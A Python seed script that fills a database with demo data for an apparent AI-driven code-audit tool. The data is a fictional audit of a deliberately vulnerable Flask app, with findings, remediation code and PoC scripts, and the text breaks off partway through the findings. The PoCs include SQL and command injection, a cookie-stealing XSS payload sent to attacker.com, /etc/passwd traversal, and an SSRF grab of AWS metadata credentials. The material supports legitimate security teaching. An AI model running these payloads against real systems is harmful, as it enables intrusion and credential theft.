#!/usr/bin/env python3
"""
create Agent Audit task demo data
used to generate HTML Report sample display

Operation mode:
cd backend && python -m scripts.create_agent_demo_data
"""

import asyncio
import json
import uuid
import sys
import os
from datetime import datetime, timedelta, timezone

# addbackenddirectory to path
sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))

from sqlalchemy.ext.asyncio import create_async_engine, AsyncSession
from sqlalchemy.orm import sessionmaker
from sqlalchemy.future import select

from app.core.config import settings
from app.models.user import User
from app.models.project import Project
from app.models.agent_task import (
    AgentTask, AgentEvent, AgentFinding, AgentTreeNode, AgentCheckpoint,
    AgentTaskStatus, AgentTaskPhase, AgentEventType,
    VulnerabilitySeverity, VulnerabilityType, FindingStatus
)


# Demo data configuration
DEMO_PROJECT_NAME = "VulnWebApp - Safety Demonstration Project"
DEMO_TASK_NAME = "Intelligent vulnerability mining and auditing - Complete example"


async def get_or_create_demo_project(db: AsyncSession, user_id: str) -> Project:
    """Get or create a demo project"""
    result = await db.execute(
        select(Project).where(Project.name == DEMO_PROJECT_NAME)
    )
    project = result.scalars().first()

    if not project:
        project = Project(
            name=DEMO_PROJECT_NAME,
            description="for demonstration Agent Examples of smart audit capabilities Web Application projects contain multiple common security vulnerabilities",
            source_type="zip",
            owner_id=user_id,
            is_active=True,
            default_branch="main",
            programming_languages=json.dumps(["Python", "JavaScript", "SQL"]),
            created_at=datetime.now(timezone.utc) - timedelta(days=7),
        )
        db.add(project)
        await db.flush()
        print(f" Create demo project: {project.name}")
    else:
        print(f"Demo project already exists: {project.name}")

    return project


async def create_agent_demo_task(db: AsyncSession, project: Project, user_id: str) -> AgentTask:
    """create Agent Audit task demo data"""

    # Check if it already exists
    result = await db.execute(
        select(AgentTask).where(AgentTask.name == DEMO_TASK_NAME)
    )
    existing = result.scalars().first()
    if existing:
        print(f"Delete existing demo tasks: {existing.id}")
        await db.delete(existing)
        await db.flush()

    now = datetime.now(timezone.utc)
    task_start = now - timedelta(minutes=15)
    task_end = now - timedelta(minutes=2)

    # create Agent Task
    task = AgentTask(
        id=str(uuid.uuid4()),
        project_id=project.id,
        created_by=user_id,
        name=DEMO_TASK_NAME,
        description="Yes VulnWebApp Conduct a comprehensive security vulnerability scan, including SQL injection,XSSDetection and verification of common vulnerability types such as command injection",
        task_type="agent_audit",

        # Configuration
        audit_scope={"include": ["**/*.py", "**/*.js", "**/*.html"], "exclude": ["tests/*", "node_modules/*"]},
        target_vulnerabilities=["sql_injection", "xss", "command_injection", "path_traversal", "ssrf", "hardcoded_secret"],
        verification_level="sandbox",
        branch_name="main",
        exclude_patterns=["*.test.py", "*.spec.js", "__pycache__/*"],

        # LLM Configuration
        llm_config={"provider": "openai", "model": "gpt-4", "temperature": 0.1},
        agent_config={"max_depth": 3, "enable_verification": True, "enable_poc_generation": True},
        max_iterations=50,
        token_budget=100000,
        timeout_seconds=1800,

        # Status
        status=AgentTaskStatus.COMPLETED,
        current_phase=AgentTaskPhase.REPORTING,
        current_step="Report generation completed",

        # progress statistics
        total_files=48,
        indexed_files=48,
        analyzed_files=48,
        total_chunks=156,

        # Agent statistics
        total_iterations=32,
        tool_calls_count=87,
        tokens_used=45680,

        # Discover statistics
        findings_count=8,
        verified_count=6,
        false_positive_count=1,

        # Severity Statistics
        critical_count=2,
        high_count=3,
        medium_count=2,
        low_count=1,

        # Rating
        quality_score=72.5,
        security_score=35.8,

        # audit plan
        audit_plan={
            "phases": [
                {"name": "code index", "description": "Establish code vector index to support semantic retrieval"},
                {"name": "Entry point identification", "description": "Identify user input entry points and sensitiveAPI"},
                {"name": "Vulnerability pattern matching", "description": "Detection based on known vulnerability patterns"},
                {"name": "data flow analysis", "description": "Track tainted data flow and verify vulnerability accessibility"},
                {"name": "Sandbox verification", "description": "Verify vulnerability exploitability in an isolated environment"},
                {"name": "PoC generate", "description": "Generate proof-of-concept code for verified vulnerabilities"},
            ],
            "focus_areas": ["User authentication module", "Database query interface", "File upload function", "API endpoint"],
        },

        # Timestamp
        created_at=task_start - timedelta(minutes=1),
        started_at=task_start,
        completed_at=task_end,
    )

    db.add(task)
    await db.flush()
    print(f" create Agent Task: {task.id}")

    return task


async def create_agent_events(db: AsyncSession, task: AgentTask) -> list:
    """create Agent event stream"""

    events = []
    base_time = task.started_at
    sequence = 0

    def add_event(event_type: str, message: str, phase: str = None,
                  tool_name: str = None, tool_input: dict = None,
                  tool_output: dict = None, tool_duration_ms: int = None,
                  finding_id: str = None, tokens_used: int = 0,
                  metadata: dict = None, time_offset_seconds: int = 0):
        nonlocal sequence
        sequence += 1
        event = AgentEvent(
            id=str(uuid.uuid4()),
            task_id=task.id,
            event_type=event_type,
            phase=phase,
            message=message,
            tool_name=tool_name,
            tool_input=tool_input,
            tool_output=tool_output,
            tool_duration_ms=tool_duration_ms,
            finding_id=finding_id,
            tokens_used=tokens_used,
            event_metadata=metadata,
            sequence=sequence,
            created_at=base_time + timedelta(seconds=time_offset_seconds),
        )
        events.append(event)
        return event

    # ========== Task start ==========
    add_event(
        AgentEventType.TASK_START,
        "Agent The audit task is started and intelligent vulnerability mining begins.",
        metadata={"target_vulnerabilities": task.target_vulnerabilities},
        time_offset_seconds=0
    )

    # ========== planning stage ==========
    add_event(
        AgentEventType.PHASE_START,
        "Entering the planning stage - Analyze project structure and formulate audit strategy",
        phase=AgentTaskPhase.PLANNING,
        time_offset_seconds=5
    )

    add_event(
        AgentEventType.THINKING,
        "Analyze Project Structure: Detected Flask Web The application framework includes modules such as user authentication, database operations, and file processing. focus on SQL injection,XSS, command injection and other high-risk vulnerabilities.",
        phase=AgentTaskPhase.PLANNING,
        tokens_used=450,
        time_offset_seconds=10
    )

    add_event(
        AgentEventType.PLANNING,
        "Develop an audit plan:1) Index code base 2) Identify entry points 3) pattern match detection 4) data flow analysis 5) Sandbox verification 6) Generate report",
        phase=AgentTaskPhase.PLANNING,
        tokens_used=380,
        time_offset_seconds=15
    )

    add_event(
        AgentEventType.PHASE_COMPLETE,
        "The planning phase is completed and the 12 high priority checkpoint",
        phase=AgentTaskPhase.PLANNING,
        time_offset_seconds=20
    )

    # ========== indexing phase ==========
    add_event(
        AgentEventType.PHASE_START,
        "Entering the indexing stage - Build code vector index",
        phase=AgentTaskPhase.INDEXING,
        time_offset_seconds=25
    )

    add_event(
        AgentEventType.TOOL_CALL,
        "call RAG Indexing tool for processing source code files",
        phase=AgentTaskPhase.INDEXING,
        tool_name="rag_index",
        tool_input={"paths": ["app/", "routes/", "models/", "utils/"], "chunk_size": 1500},
        time_offset_seconds=30
    )

    add_event(
        AgentEventType.RAG_RESULT,
        "Code indexing completed:48 files,156 code blocks, vector dimensions 1536",
        phase=AgentTaskPhase.INDEXING,
        tool_name="rag_index",
        tool_output={"files_indexed": 48, "chunks_created": 156, "vector_dim": 1536},
        tool_duration_ms=8500,
        time_offset_seconds=45
    )

    add_event(
        AgentEventType.PHASE_COMPLETE,
        "Indexing phase completed",
        phase=AgentTaskPhase.INDEXING,
        time_offset_seconds=50
    )

    # ========== analysis stage ==========
    add_event(
        AgentEventType.PHASE_START,
        "Entering the analysis stage - Perform vulnerability detection",
        phase=AgentTaskPhase.ANALYSIS,
        time_offset_seconds=55
    )

    # SQL Injection detection
    add_event(
        AgentEventType.THINKING,
        "Start testing SQL Injection vulnerability: Search the database to query related codes, identify user input and splice it into SQL statement pattern",
        phase=AgentTaskPhase.ANALYSIS,
        tokens_used=320,
        time_offset_seconds=60
    )

    add_event(
        AgentEventType.RAG_QUERY,
        "Semantic retrieval: Find SQL Query and user input handling code",
        phase=AgentTaskPhase.ANALYSIS,
        tool_name="rag_search",
        tool_input={"query": "SQL query user input parameter database execute", "top_k": 10},
        time_offset_seconds=65
    )

    add_event(
        AgentEventType.TOOL_CALL,
        "read file: app/routes/user.py",
        phase=AgentTaskPhase.ANALYSIS,
        tool_name="read_file",
        tool_input={"path": "app/routes/user.py", "start_line": 45, "end_line": 80},
        time_offset_seconds=70
    )

    add_event(
        AgentEventType.FINDING_NEW,
        "discover SQL injection vulnerability [Critical]",
        phase=AgentTaskPhase.ANALYSIS,
        metadata={"vulnerability_type": "sql_injection", "severity": "critical", "file": "app/routes/user.py", "line": 52},
        time_offset_seconds=80
    )

    # XSS Detection
    add_event(
        AgentEventType.THINKING,
        "Start testing XSS Vulnerabilities: Search HTML Rendering and user input and output related code",
        phase=AgentTaskPhase.ANALYSIS,
        tokens_used=280,
        time_offset_seconds=120
    )

    add_event(
        AgentEventType.TOOL_CALL,
        "read file: app/templates/comment.html",
        phase=AgentTaskPhase.ANALYSIS,
        tool_name="read_file",
        tool_input={"path": "app/templates/comment.html"},
        time_offset_seconds=130
    )

    add_event(
        AgentEventType.FINDING_NEW,
        "Discover storage type XSS loopholes [High]",
        phase=AgentTaskPhase.ANALYSIS,
        metadata={"vulnerability_type": "xss", "severity": "high", "file": "app/templates/comment.html", "line": 28},
        time_offset_seconds=145
    )

    # Command injection detection
    add_event(
        AgentEventType.RAG_QUERY,
        "Semantic retrieval: Find code related to system command execution",
        phase=AgentTaskPhase.ANALYSIS,
        tool_name="rag_search",
        tool_input={"query": "os.system subprocess shell command execute", "top_k": 10},
        time_offset_seconds=180
    )

    add_event(
        AgentEventType.FINDING_NEW,
        "Command injection vulnerability discovered [Critical]",
        phase=AgentTaskPhase.ANALYSIS,
        metadata={"vulnerability_type": "command_injection", "severity": "critical", "file": "app/utils/backup.py", "line": 34},
        time_offset_seconds=210
    )

    # Path traversal detection
    add_event(
        AgentEventType.TOOL_CALL,
        "Analyze file operation code",
        phase=AgentTaskPhase.ANALYSIS,
        tool_name="analyze_code",
        tool_input={"pattern": "file path user input", "scope": "app/routes/"},
        time_offset_seconds=250
    )

    add_event(
        AgentEventType.FINDING_NEW,
        "Path traversal vulnerability discovered [High]",
        phase=AgentTaskPhase.ANALYSIS,
        metadata={"vulnerability_type": "path_traversal", "severity": "high", "file": "app/routes/download.py", "line": 18},
        time_offset_seconds=280
    )

    # SSRF Detection
    add_event(
        AgentEventType.FINDING_NEW,
        "discover SSRF loopholes [High]",
        phase=AgentTaskPhase.ANALYSIS,
        metadata={"vulnerability_type": "ssrf", "severity": "high", "file": "app/routes/proxy.py", "line": 42},
        time_offset_seconds=320
    )

    # Hardcoded key detection
    add_event(
        AgentEventType.TOOL_CALL,
        "Scan for hardcoded keys and sensitive information",
        phase=AgentTaskPhase.ANALYSIS,
        tool_name="secret_scan",
        tool_input={"patterns": ["api_key", "password", "secret", "token"]},
        time_offset_seconds=360
    )

    add_event(
        AgentEventType.FINDING_NEW,
        "Hardcoded found API key [Medium]",
        phase=AgentTaskPhase.ANALYSIS,
        metadata={"vulnerability_type": "hardcoded_secret", "severity": "medium", "file": "app/config.py", "line": 15},
        time_offset_seconds=380
    )

    add_event(
        AgentEventType.FINDING_NEW,
        "Weak encryption configuration found [Medium]",
        phase=AgentTaskPhase.ANALYSIS,
        metadata={"vulnerability_type": "weak_crypto", "severity": "medium", "file": "app/utils/crypto.py", "line": 8},
        time_offset_seconds=400
    )

    add_event(
        AgentEventType.FINDING_NEW,
        "Found that debug mode is not turned off [Low]",
        phase=AgentTaskPhase.ANALYSIS,
        metadata={"vulnerability_type": "security_misconfiguration", "severity": "low", "file": "app/__init__.py", "line": 25},
        time_offset_seconds=420
    )

    add_event(
        AgentEventType.PHASE_COMPLETE,
        "The analysis phase is completed and it is found that 8 potential vulnerability",
        phase=AgentTaskPhase.ANALYSIS,
        time_offset_seconds=450
    )

    # ========== Verification phase ==========
    add_event(
        AgentEventType.PHASE_START,
        "Entering verification stage - Validate vulnerabilities in a sandbox environment",
        phase=AgentTaskPhase.VERIFICATION,
        time_offset_seconds=460
    )

    # SQL Injection verification
    add_event(
        AgentEventType.SANDBOX_START,
        "Start sandbox environment verification SQL injection vulnerability",
        phase=AgentTaskPhase.VERIFICATION,
        tool_name="sandbox",
        time_offset_seconds=470
    )

    add_event(
        AgentEventType.SANDBOX_EXEC,
        "execute SQL Inject PoC:' OR '1'='1' --",
        phase=AgentTaskPhase.VERIFICATION,
        tool_name="sandbox",
        tool_input={"payload": "' OR '1'='1' --", "target": "/api/user/search?name="},
        time_offset_seconds=480
    )

    add_event(
        AgentEventType.SANDBOX_RESULT,
        "SQL Injection verification successful - Successfully bypassed authentication to obtain all user data",
        phase=AgentTaskPhase.VERIFICATION,
        tool_name="sandbox",
        tool_output={"success": True, "response_code": 200, "data_leaked": True},
        tool_duration_ms=1200,
        time_offset_seconds=490
    )

    add_event(
        AgentEventType.FINDING_VERIFIED,
        "SQL Injection vulnerability verified [Critical]",
        phase=AgentTaskPhase.VERIFICATION,
        time_offset_seconds=495
    )

    # Command injection verification
    add_event(
        AgentEventType.SANDBOX_EXEC,
        "Execute command injection PoC:; id; whoami",
        phase=AgentTaskPhase.VERIFICATION,
        tool_name="sandbox",
        tool_input={"payload": "; id; whoami", "target": "/api/backup?filename="},
        time_offset_seconds=520
    )

    add_event(
        AgentEventType.SANDBOX_RESULT,
        "Command injection verification successful - Successfully execute any system command",
        phase=AgentTaskPhase.VERIFICATION,
        tool_name="sandbox",
        tool_output={"success": True, "output": "uid=1000(www-data) gid=1000(www-data)"},
        tool_duration_ms=800,
        time_offset_seconds=535
    )

    add_event(
        AgentEventType.FINDING_VERIFIED,
        "Command injection vulnerability verified [Critical]",
        phase=AgentTaskPhase.VERIFICATION,
        time_offset_seconds=540
    )

    # XSS Verify
    add_event(
        AgentEventType.SANDBOX_EXEC,
        "execute XSS PoC:<script>alert('XSS')</script>",
        phase=AgentTaskPhase.VERIFICATION,
        tool_name="sandbox",
        tool_input={"payload": "<script>alert('XSS')</script>", "target": "/api/comment"},
        time_offset_seconds=560
    )

    add_event(
        AgentEventType.FINDING_VERIFIED,
        "storage type XSS Vulnerability verified [High]",
        phase=AgentTaskPhase.VERIFICATION,
        time_offset_seconds=580
    )

    # Path traversal verification
    add_event(
        AgentEventType.SANDBOX_EXEC,
        "Execute path traversal PoC:../../../etc/passwd",
        phase=AgentTaskPhase.VERIFICATION,
        tool_name="sandbox",
        tool_input={"payload": "../../../etc/passwd", "target": "/api/download?file="},
        time_offset_seconds=600
    )

    add_event(
        AgentEventType.FINDING_VERIFIED,
        "Path traversal vulnerability verified [High]",
        phase=AgentTaskPhase.VERIFICATION,
        time_offset_seconds=620
    )

    # SSRF Verify
    add_event(
        AgentEventType.SANDBOX_EXEC,
        "execute SSRF PoC:http://169.254.169.254/latest/meta-data/",
        phase=AgentTaskPhase.VERIFICATION,
        tool_name="sandbox",
        tool_input={"payload": "http://169.254.169.254/latest/meta-data/", "target": "/api/proxy?url="},
        time_offset_seconds=640
    )

    add_event(
        AgentEventType.FINDING_VERIFIED,
        "SSRF Vulnerability verified [High]",
        phase=AgentTaskPhase.VERIFICATION,
        time_offset_seconds=660
    )

    # False positive elimination
    add_event(
        AgentEventType.THINKING,
        "Verify hardcoded keys: check if it's a test/Example configuration",
        phase=AgentTaskPhase.VERIFICATION,
        tokens_used=180,
        time_offset_seconds=680
    )

    add_event(
        AgentEventType.FINDING_FALSE_POSITIVE,
        "Hardcoded keys are false positives - This file configures the template for the example",
        phase=AgentTaskPhase.VERIFICATION,
        metadata={"reason": "File is example configuration template, not production code"},
        time_offset_seconds=700
    )

    add_event(
        AgentEventType.PHASE_COMPLETE,
        "Verification phase completed:6 vulnerabilities have been verified,1 false positives eliminated",
        phase=AgentTaskPhase.VERIFICATION,
        time_offset_seconds=720
    )

    # ========== reporting stage ==========
    add_event(
        AgentEventType.PHASE_START,
        "Enter reporting stage - Generate security audit report",
        phase=AgentTaskPhase.REPORTING,
        time_offset_seconds=730
    )

    add_event(
        AgentEventType.TOOL_CALL,
        "Generate vulnerability details and remediation recommendations",
        phase=AgentTaskPhase.REPORTING,
        tool_name="generate_report",
        tool_input={"format": "html", "include_poc": True, "include_fix": True},
        time_offset_seconds=740
    )

    add_event(
        AgentEventType.INFO,
        "Report generation completed: Contains 8 a discovery,6 verified vulnerabilities, detailed remediation recommendations, and PoC code",
        phase=AgentTaskPhase.REPORTING,
        time_offset_seconds=760
    )

    add_event(
        AgentEventType.PHASE_COMPLETE,
        "Reporting stage completed",
        phase=AgentTaskPhase.REPORTING,
        time_offset_seconds=770
    )

    # ========== Mission accomplished ==========
    add_event(
        AgentEventType.TASK_COMPLETE,
        "Agent Audit task completed! discover 8 security issues, including 2 a serious,3 a high risk,2 A medium risk,1 low risk",
        metadata={
            "total_findings": 8,
            "verified": 6,
            "false_positives": 1,
            "severity_distribution": {"critical": 2, "high": 3, "medium": 2, "low": 1},
            "duration_seconds": 780,
            "tokens_used": 45680,
        },
        time_offset_seconds=780
    )

    # Save events in batches
    for event in events:
        db.add(event)

    await db.flush()
    print(f" Created {len(events)} a Agent event")

    return events


async def create_agent_findings(db: AsyncSession, task: AgentTask) -> list:
    """create Agent Vulnerabilities discovered"""

    findings_data = [
        {
            "vulnerability_type": VulnerabilityType.SQL_INJECTION,
            "severity": VulnerabilitySeverity.CRITICAL,
            "title": "User search interface exists SQL injection vulnerability",
            "description": "in /api/user/search In the interface, the user input name Parameters are spliced directly to SQL In the query statement, without any filtering or parameterization, the attacker can execute arbitrary actions by constructing malicious input. SQL statement.",
            "file_path": "app/routes/user.py",
            "line_start": 52,
            "line_end": 58,
            "function_name": "search_user",
            "code_snippet": '''@app.route('/api/user/search')
def search_user():
    name = request.args.get('name', '')
    # Danger: Splicing user input directly intoSQLstatement
    query = f"SELECT * FROM users WHERE name LIKE '%{name}%'"
    result = db.execute(query)
    return jsonify(result.fetchall())''',
            "source": "request.args.get('name')",
            "sink": "db.execute(query)",
            "dataflow_path": [
                {"step": 1, "location": "line 54", "description": "User input from request.args.get() get"},
                {"step": 2, "location": "line 56", "description": "User input is spliced directly into SQL string"},
                {"step": 3, "location": "line 57", "description": "spliced SQL be executed"},
            ],
            "status": FindingStatus.VERIFIED,
            "is_verified": True,
            "verification_method": "Sandbox verification - successfully executed SQL injection attack",
            "verification_result": {"success": True, "payload": "' OR '1'='1' --", "impact": "Bypass authentication and obtain all user data"},
            "has_poc": True,
            "poc_code": '''import requests

# SQL Inject PoC
target_url = "http://target.com/api/user/search"

# Payload: Get all users by bypassing authentication
payload = "' OR '1'='1' --"

response = requests.get(target_url, params={"name": payload})
print(f"Status: {response.status_code}")
print(f"Data: {response.json()}")

# Expected result: Return all user data, not just users matching the search criteria''',
            "poc_description": "by in name Inject into parameters SQL statement, bypassing the query conditions to obtain all user information in the database",
            "poc_steps": [
                "access target URL: /api/user/search?name=' OR '1'='1' --",
                "Observe the response: all user data should be returned",
                "Further Utilization: You can try UNION Inject to get data from other tables",
            ],
            "suggestion": "Use parameterized queries or ORM frame to prevent SQL Inject",
            "fix_code": '''@app.route('/api/user/search')
def search_user():
    name = request.args.get('name', '')
    # Fix: Use parameterized queries
    query = "SELECT * FROM users WHERE name LIKE :name"
    result = db.execute(query, {"name": f"%{name}%"})
    return jsonify(result.fetchall())''',
            "fix_description": "Use SQLAlchemy Parameterized query function, user input is passed as parameters instead of directly spliced into SQL in the sentence",
            "references": [
                {"type": "CWE", "id": "CWE-89", "url": "https://cwe.mitre.org/data/definitions/89.html"},
                {"type": "OWASP", "id": "A03:2021", "url": "https://owasp.org/Top10/A03_2021-Injection/"},
            ],
            "ai_explanation": "This is a typical SQL Injection vulnerabilities. The code directly splices user input into SQL There is no escaping or parameterization in the query string. An attacker can use special characters (such as single quotes) to close the original SQL statement, and then inject your own SQL code.",
            "ai_confidence": 0.98,
            "xai_what": "SQL Injection is a code injection technique in which an attacker inserts malicious SQL Code to manipulate database queries.",
            "xai_why": "This vulnerability exists because developers directly splice user input into SQL In the statement, no parameterized query or input validation is used.",
            "xai_how": "An attacker can name Enter parameters ' OR '1'='1' -- to bypass query conditions, or use UNION SELECT to get data from other tables.",
            "xai_impact": "An attacker can:1) Bypass authentication 2) Read sensitive data 3) Modify or delete data 4) Execute system commands under certain circumstances.",
            "cvss_score": 9.8,
            "cvss_vector": "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H",
            "tags": ["owasp-top10", "injection", "database", "authentication-bypass"],
        },
        {
            "vulnerability_type": VulnerabilityType.COMMAND_INJECTION,
            "severity": VulnerabilitySeverity.CRITICAL,
            "title": "There is a command injection vulnerability in the backup function",
            "description": "In the backup function, the user-supplied filename parameter is passed directly to os.system() function execution, an attacker can pass the command delimiter (e.g. ; or |) to inject arbitrary system commands.",
            "file_path": "app/utils/backup.py",
            "line_start": 34,
            "line_end": 40,
            "function_name": "create_backup",
            "code_snippet": '''def create_backup(filename):
    """Create backup file"""
    # Danger: Passing user input directly to system commands
    backup_path = f"/backups/{filename}.tar.gz"
    cmd = f"tar -czf {backup_path} /data/"
    os.system(cmd)  # Command injection risk
    return backup_path''',
            "source": "filename parameters",
            "sink": "os.system(cmd)",
            "dataflow_path": [
                {"step": 1, "location": "line 34", "description": "filename Parameters are passed in from outside"},
                {"step": 2, "location": "line 36", "description": "filename Spliced to shell command"},
                {"step": 3, "location": "line 37", "description": "command passed os.system() execute"},
            ],
            "status": FindingStatus.VERIFIED,
            "is_verified": True,
            "verification_method": "Sandbox verification - Successfully execute any command",
            "verification_result": {"success": True, "payload": "; id; whoami", "output": "uid=1000(www-data)"},
            "has_poc": True,
            "poc_code": '''import requests

# command injection PoC
target_url = "http://target.com/api/backup"

# Payload: Inject system commands
payload = "test; id; cat /etc/passwd"

response = requests.post(target_url, json={"filename": payload})
print(f"Response: {response.text}")

# Expected result: server execution id and cat /etc/passwd command''',
            "poc_description": "by in filename Inject semicolons and system commands into parameters to execute arbitrary code on the server",
            "poc_steps": [
                "construct malicious filename: test; id; cat /etc/passwd",
                "Send request to /api/backup interface",
                "Observe command execution results in server responses or logs",
            ],
            "suggestion": "avoid using os.system(), use subprocess module and disable shell=True, perform strict whitelist validation on user input",
            "fix_code": '''import subprocess
import re

def create_backup(filename):
    """Create backup file - Safe version"""
    # Fix: Verify filenames contain only safe characters
    if not re.match(r'^[a-zA-Z0-9_-]+$', filename):
        raise ValueError("Invalid filename")

    backup_path = f"/backups/{filename}.tar.gz"
    # Fix: Use subprocess and pass the parameter list
    subprocess.run(
        ["tar", "-czf", backup_path, "/data/"],
        check=True,
        shell=False  # Disableshell
    )
    return backup_path''',
            "fix_description": "1) Verify that filenames contain only safe characters using regular expressions 2) Use subprocess.run() substitute os.system() 3) Disable shell mode, passing arguments as a list",
            "references": [
                {"type": "CWE", "id": "CWE-78", "url": "https://cwe.mitre.org/data/definitions/78.html"},
                {"type": "OWASP", "id": "A03:2021", "url": "https://owasp.org/Top10/A03_2021-Injection/"},
            ],
            "ai_explanation": "This is a serious command injection vulnerability.os.system() function will pass shell Executing a command, when user input is spliced directly into the command string, an attacker can use shell special characters (such as ;,|,&&) to inject additional commands.",
            "ai_confidence": 0.99,
            "xai_what": "Command injection allows an attacker to execute arbitrary operating system commands on the target system.",
            "xai_why": "The vulnerability exists because user input is spliced directly into shell In the command, no filtering or escaping is done.",
            "xai_how": "An attacker can filename Enter parameters ; rm -rf / to delete server files, or perform a rebound shell Get control of the server.",
            "xai_impact": "Complete server control, including: reading sensitive files, installing backdoors, lateral movement, data theft, service interruption, etc.",
            "cvss_score": 10.0,
            "cvss_vector": "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H",
            "tags": ["owasp-top10", "injection", "rce", "critical"],
        },
        {
            "vulnerability_type": VulnerabilityType.XSS,
            "severity": VulnerabilitySeverity.HIGH,
            "title": "The comment function has a storage type XSS loopholes",
            "description": "User-submitted review content is displayed without HTML Escaped rendering allows attackers to inject malicious content into comments JavaScript Code that is executed when other users view the comment.",
            "file_path": "app/templates/comment.html",
            "line_start": 28,
            "line_end": 32,
            "function_name": None,
            "code_snippet": '''<div class="comment-list">
    {% for comment in comments %}
    <div class="comment-item">
        <p class="comment-content">{{ comment.content | safe }}</p>
        <!-- Danger: use safe Filter has auto-escaping disabled -->
    </div>
    {% endfor %}
</div>''',
            "source": "comment.content (User submitted comments)",
            "sink": "{{ comment.content | safe }}",
            "status": FindingStatus.VERIFIED,
            "is_verified": True,
            "verification_method": "Sandbox verification - XSS payload successfully executed",
            "verification_result": {"success": True, "payload": "<script>alert('XSS')</script>"},
            "has_poc": True,
            "poc_code": """import requests

# storage type XSS PoC
target_url = "http://target.com/api/comment"

# Payload: steal users Cookie
payload = '<script>fetch("https://attacker.com/steal?cookie="+document.cookie)</script>'

response = requests.post(target_url, json={"content": payload})
print(f"Comment posted: {response.status_code}")

# The malicious script is automatically executed when other users visit the comment page""",
            "poc_description": "By injecting in comments JavaScript code that steals the page when other users view it Cookie",
            "suggestion": "Remove safe filter, let Jinja2 auto-escaping HTML special characters",
            "fix_code": '''<div class="comment-list">
    {% for comment in comments %}
    <div class="comment-item">
        <!-- Fix: remove safe filter, use auto-escaping -->
        <p class="comment-content">{{ comment.content }}</p>
    </div>
    {% endfor %}
</div>''',
            "fix_description": "Remove | safe filter, let Jinja2 The template engine automatically processes user content HTML escape",
            "references": [
                {"type": "CWE", "id": "CWE-79", "url": "https://cwe.mitre.org/data/definitions/79.html"},
                {"type": "OWASP", "id": "A03:2021", "url": "https://owasp.org/Top10/A03_2021-Injection/"},
            ],
            "ai_confidence": 0.96,
            "xai_what": "storage type XSS It means that the malicious script is permanently stored on the target server and will be automatically executed when the user accesses the page containing the script.",
            "xai_why": "The vulnerability exists because the template uses safe filter, disabled Jinja2 of automatic HTML Escape function.",
            "xai_how": "The attacker's submission contains <script> Tags comments, when other users browse the comments, the malicious script will be executed in their browsers.",
            "xai_impact": "Session hijacking, phishing attacks, malicious redirects, keylogging, cryptocurrency mining, etc.",
            "cvss_score": 8.1,
            "cvss_vector": "CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:U/C:H/I:H/A:N",
            "tags": ["owasp-top10", "xss", "stored-xss", "frontend"],
        },
        {
            "vulnerability_type": VulnerabilityType.PATH_TRAVERSAL,
            "severity": VulnerabilitySeverity.HIGH,
            "title": "There is a path traversal vulnerability in the file download interface",
            "description": "The file download interface directly uses the file name parameters provided by the user to construct the file path without verifying whether the path is within the allowed directory range. Attackers can use ../ Serial access to arbitrary files.",
            "file_path": "app/routes/download.py",
            "line_start": 18,
            "line_end": 26,
            "function_name": "download_file",
            "code_snippet": '''@app.route('/api/download')
def download_file():
    filename = request.args.get('file')
    # Danger: Directly splicing user-input build paths
    file_path = os.path.join('/uploads/', filename)

    if os.path.exists(file_path):
        return send_file(file_path)
    return "File not found", 404''',
            "source": "request.args.get('file')",
            "sink": "send_file(file_path)",
            "status": FindingStatus.VERIFIED,
            "is_verified": True,
            "verification_method": "Sandbox verification - Read successfully /etc/passwd",
            "verification_result": {"success": True, "payload": "../../../etc/passwd", "file_read": True},
            "has_poc": True,
            "poc_code": '''import requests

# path traversal PoC
target_url = "http://target.com/api/download"

# Payload: Read sensitive system files
payload = "../../../etc/passwd"

response = requests.get(target_url, params={"file": payload})
print(f"File content:\\n{response.text}")''',
            "suggestion": "Use os.path.realpath() After parsing the path, verify whether it is within the allowed directory",
            "fix_code": '''import os
from pathlib import Path

UPLOAD_DIR = Path('/uploads/').resolve()

@app.route('/api/download')
def download_file():
    filename = request.args.get('file')

    # Fix: parse real path and verify
    file_path = (UPLOAD_DIR / filename).resolve()

    # Make sure the file is in an allowed directory
    if not str(file_path).startswith(str(UPLOAD_DIR)):
        return "Access denied", 403

    if file_path.exists():
        return send_file(file_path)
    return "File not found", 404''',
            "references": [
                {"type": "CWE", "id": "CWE-22", "url": "https://cwe.mitre.org/data/definitions/22.html"},
            ],
            "ai_confidence": 0.95,
            "cvss_score": 7.5,
            "cvss_vector": "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N",
            "tags": ["path-traversal", "file-read", "lfi"],
        },
        {
            "vulnerability_type": VulnerabilityType.SSRF,
            "severity": VulnerabilitySeverity.HIGH,
            "title": "Proxy interface exists SSRF loopholes",
            "description": "The proxy interface accepts user-provided URL And initiate a request without verifying the target address. An attacker can use this vulnerability to access intranet resources or cloud metadata services.",
            "file_path": "app/routes/proxy.py",
            "line_start": 42,
            "line_end": 50,
            "function_name": "proxy_request",
            "code_snippet": '''@app.route('/api/proxy')
def proxy_request():
    target_url = request.args.get('url')
    # Danger: Directly requesting user-provided URL
    response = requests.get(target_url)
    return response.content''',
            "source": "request.args.get('url')",
            "sink": "requests.get(target_url)",
            "status": FindingStatus.VERIFIED,
            "is_verified": True,
            "verification_method": "Sandbox verification - Successfully accessed intranet metadata service",
            "verification_result": {"success": True, "payload": "http://169.254.169.254/latest/meta-data/"},
            "has_poc": True,
            "poc_code": '''import requests

# SSRF PoC - visit AWS Metadata
target_url = "http://target.com/api/proxy"
payload = "http://169.254.169.254/latest/meta-data/iam/security-credentials/"

response = requests.get(target_url, params={"url": payload})
print(f"AWS Credentials:\\n{response.text}")''',
            "suggestion": "realize URL Whitelist verification, prohibiting access to intranet addresses and metadata services",
            "fix_code": '''from urllib.parse import urlparse
import ipaddress

ALLOWED_HOSTS = ['api.example.com', 'cdn.example.com']

def is_safe_url(url):
    parsed = urlparse(url)

    # Check protocol
    if parsed.scheme not in ['http', 'https']:
        return False

    # Check if it is in the whitelist
    if parsed.hostname not in ALLOWED_HOSTS:
        return False

    # Check whether it is an intranet address
    try:
        ip = ipaddress.ip_address(parsed.hostname)
        if ip.is_private or ip.is_loopback:
            return False
    except ValueError:
        pass

    return True

@app.route('/api/proxy')
def proxy_request():
    target_url = request.args.get('url')

    if not is_safe_url(target_url):
        return "Invalid URL", 400

    response = requests.get(target_url, timeout=5)
    return response.content''',
            "references": [
